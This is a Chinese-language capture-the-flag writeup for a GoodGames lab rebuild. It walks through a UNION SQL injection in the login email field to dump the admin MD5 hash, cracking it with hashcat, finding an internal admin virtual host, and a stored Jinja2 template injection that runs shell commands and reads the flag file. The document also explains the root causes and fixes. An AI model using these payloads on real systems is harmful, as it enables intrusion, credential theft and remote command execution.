# GoodGames — Writeup

## 目标与范围

本题从公开的 Game Warrior 游戏门户开始，依次分析登录请求、SQL 查询行为、管理员密码摘要、HTTP Host 路由和内部管理页面，最终利用个人资料字段中的存储型 Jinja2 SSTI，以 Web 服务账户 `augustus` 身份读取 Flag。

当前 TTP 重建只考察 Web 服务账户的权限范围，不包含原始 HTB GoodGames 后续的 Docker 容器逃逸或宿主机 Root 阶段。当前镜像没有 Root Flag。

## 1. 侦察公开站点

先扫描目标的 TCP 服务：

~~~bash
$ nmap -sC -sV -p- <TARGET_IP>
~~~

根据扫描结果确认 HTTP 服务端口。当前 Lab 容器内的 Flask 服务监听 TCP/5000。设置目标变量并将公开站点映射到本机 hosts：

~~~bash
$ TARGET_IP=<TARGET_IP>
$ TARGET_PORT=5000
$ printf '%s goodgames.trytopwn.test\n' "$TARGET_IP" | sudo tee -a /etc/hosts
~~~

访问公开门户：

~~~bash
$ BASE_URL="http://goodgames.trytopwn.test:$TARGET_PORT"
$ curl -i "$BASE_URL/"
~~~

页面是一个游戏门户，提供游戏资讯、文章、社区和会员入口。点击登录并使用 Burp Suite 或浏览器开发者工具捕获表单请求。请求提交到 `POST /login`，包含 `email` 和 `password` 两个字段。

## 2. 分析登录请求中的 SQL Injection

普通无效凭据会得到登录失败响应。接下来分别检查请求参数，观察输入变化是否会影响认证查询。当前应用在服务端对密码计算 MD5，但将用户提供的 `email` 直接拼接到 SQL 语句中：

~~~python
query = (
    "SELECT id, username, email, password FROM user "
    f"WHERE email = '{email}' AND password = '{md5_hex(password)}'"
)
~~~

由于 `email` 没有作为独立参数绑定，攻击者可以改变查询结构。当前数据库使用 SQLite，登录查询返回四列。可以通过 UNION 将第二个 SELECT 的结果合并到原查询中，并把管理员密码摘要放入账户页面会显示的字段。

先使用 UNION SELECT 将管理员记录中的 username 与 email 放入普通账户页面会显示的字段。这里通过 username 条件选择管理员记录，不需要预先知道管理员邮箱：

~~~bash
$ curl -i -c main-cookies.txt -b main-cookies.txt \
  --data-urlencode "email=missing@goodgames.test' UNION SELECT 1,username,email,password FROM user WHERE username='admin' -- " \
  --data-urlencode "password=not-the-password" \
  "$BASE_URL/login"

$ curl -sS -b main-cookies.txt "$BASE_URL/account" | grep -Eo 'Welcome, admin|admin@goodgames.trytopwn.test'
Welcome, admin
admin@goodgames.trytopwn.test
~~~

这确认了管理员记录的用户名和邮箱。随后把 password 列放到 username 字段，再通过同一个账户页面读取摘要：

~~~bash
$ curl -i -c main-cookies.txt -b main-cookies.txt \
  --data-urlencode "email=missing@goodgames.test' UNION SELECT 1,password,email,password FROM user WHERE username='admin' -- " \
  --data-urlencode "password=not-the-password" \
  "$BASE_URL/login"

$ curl -sS -b main-cookies.txt "$BASE_URL/account" | grep -o 'Welcome, [0-9a-f]\{32\}'
Welcome, 2b22337f218b2d82dfc3b6f77e7cb8ec
~~~

返回值是管理员账户的 32 位十六进制密码摘要。它来自数据库查询结果，而不是静态页面或前端 JavaScript。
## 3. 离线恢复管理员口令

数据库中的摘要使用 MD5。将摘要保存到文件，使用 Hashcat 的 MD5 模式进行离线字典恢复：

~~~bash
$ printf '%s\n' '2b22337f218b2d82dfc3b6f77e7cb8ec' > admin.hash
$ hashcat -m 0 admin.hash /usr/share/wordlists/rockyou.txt
~~~

恢复结果：

~~~text
2b22337f218b2d82dfc3b6f77e7cb8ec:superadministrator
~~~

这里的口令恢复发生在本地离线环境，不需要对在线登录表单进行大量密码尝试。当前 Lab 将这组管理员凭据复用于独立的管理站点。

## 4. 发现内部管理虚拟主机

现在需要确认同一目标 IP 是否根据 HTTP Host 请求头提供不同站点。对公开域名进行虚拟主机枚举，将目标 IP 作为连接地址，并改变请求中的 Host 值。

例如，准备一个常见的管理主机名候选列表：

~~~bash
$ cat > vhosts.txt <<'EOF'
www
admin
internal
internal-admin
internal-administration
management
EOF
~~~

使用 ffuf 检查不同 Host 值下的登录页面响应：

~~~bash
$ ffuf -w vhosts.txt \
  -u "http://$TARGET_IP:$TARGET_PORT/login" \
  -H "Host: FUZZ.goodgames.trytopwn.test" \
  -mc 200
~~~

与公开站点的登录路由不同，内部管理主机返回 Volt 管理界面的登录页。确认主机名后，将它加入本机 hosts：

~~~bash
$ printf '%s internal-administration.goodgames.trytopwn.test\n' "$TARGET_IP" | sudo tee -a /etc/hosts
$ ADMIN_URL="http://internal-administration.goodgames.trytopwn.test:$TARGET_PORT"
$ curl -i "$ADMIN_URL/login"
~~~

## 5. 使用恢复的凭据登录管理站点

内部管理站点使用独立的登录表单，用户名为 `admin`。使用刚才离线恢复的密码建立管理会话：

~~~bash
$ curl -i -c admin-cookies.txt -b admin-cookies.txt \
  --data-urlencode 'username=admin' \
  --data-urlencode 'password=superadministrator' \
  "$ADMIN_URL/login"
~~~

登录成功后访问 User Settings：

~~~bash
$ curl -i -b admin-cookies.txt "$ADMIN_URL/settings"
~~~

页面提供一个可编辑的 Username 字段。修改后，保存的值会重新显示在同一设置页面中。

## 6. 验证存储型 Jinja2 SSTI

先提交一个无害的算术表达式，确认服务端是否把保存的文本作为模板执行：

~~~bash
$ curl -sS -b admin-cookies.txt \
  --data-urlencode 'name={{7*7}}' \
  "$ADMIN_URL/settings" -o /dev/null

$ curl -sS -b admin-cookies.txt "$ADMIN_URL/settings" | grep -o 'value="49"'
value="49"
~~~

如果字段被当作普通文本处理，页面应显示原始表达式；当前页面却显示计算结果 `49`，说明输入内容被再次作为 Jinja2 模板求值。

当前实现先将用户提供的 Username 保存到 SQLite，随后调用 `render_template_string(raw_name)`。问题不是普通模板变量的自动转义，而是应用把整个用户可控字符串当作新的模板源码进行编译和渲染。

## 7. 确认执行身份并读取 Flag

在授权靶场中，可以通过 Jinja2 全局对象访问 Python 运行时。先使用无害的身份查询确认命令执行上下文：

~~~bash
$ curl -sS -b admin-cookies.txt \
  --data-urlencode "name={{ cycler.__init__.__globals__.os.popen('id -un').read() }}" \
  "$ADMIN_URL/settings" -o /dev/null

$ curl -sS -b admin-cookies.txt "$ADMIN_URL/settings" | grep -Eo 'value="augustus[^"]*"'
value="augustus"
~~~

命令实际以 `augustus` 身份运行。当前 Docker 镜像以这个非特权用户启动 Gunicorn；因此模板命令继承的是 Web 服务进程的身份，而不是容器 Root。

读取该账户可访问的 Flag：

~~~bash
$ curl -sS -b admin-cookies.txt \
  --data-urlencode "name={{ cycler.__init__.__globals__.os.popen('cat /home/augustus/user.txt').read() }}" \
  "$ADMIN_URL/settings" -o /dev/null

$ curl -sS -b admin-cookies.txt "$ADMIN_URL/settings" | grep -Eo 'value="TTP\{[a-z2-7]{16}\}"'
~~~

将返回的完整 TTP Flag 提交到平台即可完成本题。

## 漏洞根因与修复

### SQL Injection

登录处理器把 `email` 直接插入 SQL 字符串，攻击者因此可以改变 WHERE 条件并使用 UNION 返回数据库中的其他数据。应使用参数化查询：

~~~python
conn.execute(
    "SELECT id, username, email, password FROM user WHERE email = ? AND password = ?",
    (email, md5_hex(password)),
)
~~~

参数化查询让用户输入始终作为数据处理，而不是 SQL 语法的一部分。

### 弱密码摘要与凭据复用

MD5 是快速、无盐哈希，不适合存储密码。应使用带唯一 salt 的 Argon2id、scrypt 或 bcrypt，并为不同服务使用独立凭据。即使一个服务的数据库被读取，也不应让恢复出的口令直接打开另一个管理入口。

### Stored Server-Side Template Injection

应用把存储在数据库中的 Username 直接传给 `render_template_string`。用户可控内容因此从普通数据变成 Jinja2 模板源码。应使用固定模板，并将用户名作为普通上下文变量传入：

~~~python
return render_template("volt/settings.html", profile_name=raw_name)
~~~

不要对用户输入再次调用模板编译或渲染函数。

## 当前重建与原题的差异

原始 HTB GoodGames 的公开路径在 SQL Injection、弱 MD5 口令恢复和内部管理站点 SSTI 之后，还继续到容器和宿主机权限提升。当前 TTP Lab 保留真实 Flask、SQLite、Jinja2 求值和非特权 Web 服务账户，只考察 Web 服务账户的 Flag；不包含 Docker 容器逃逸、宿主机提权或 Root Flag。

## 参考资料

- Hack The Box：`[GoodGames — Machine Synopsis](https://www.hackthebox.com/machines/goodgames)`。
- 0xdf：`[HTB: GoodGames](https://0xdf.gitlab.io/2022/02/23/htb-goodgames.html)`。
- 7Rocky：`[GoodGames](https://7rocky.github.io/en/htb/goodgames/)`。
- AppSeed：`[Jinja Volt Dashboard](https://github.com/app-generator/jinja-volt-dashboard)`。
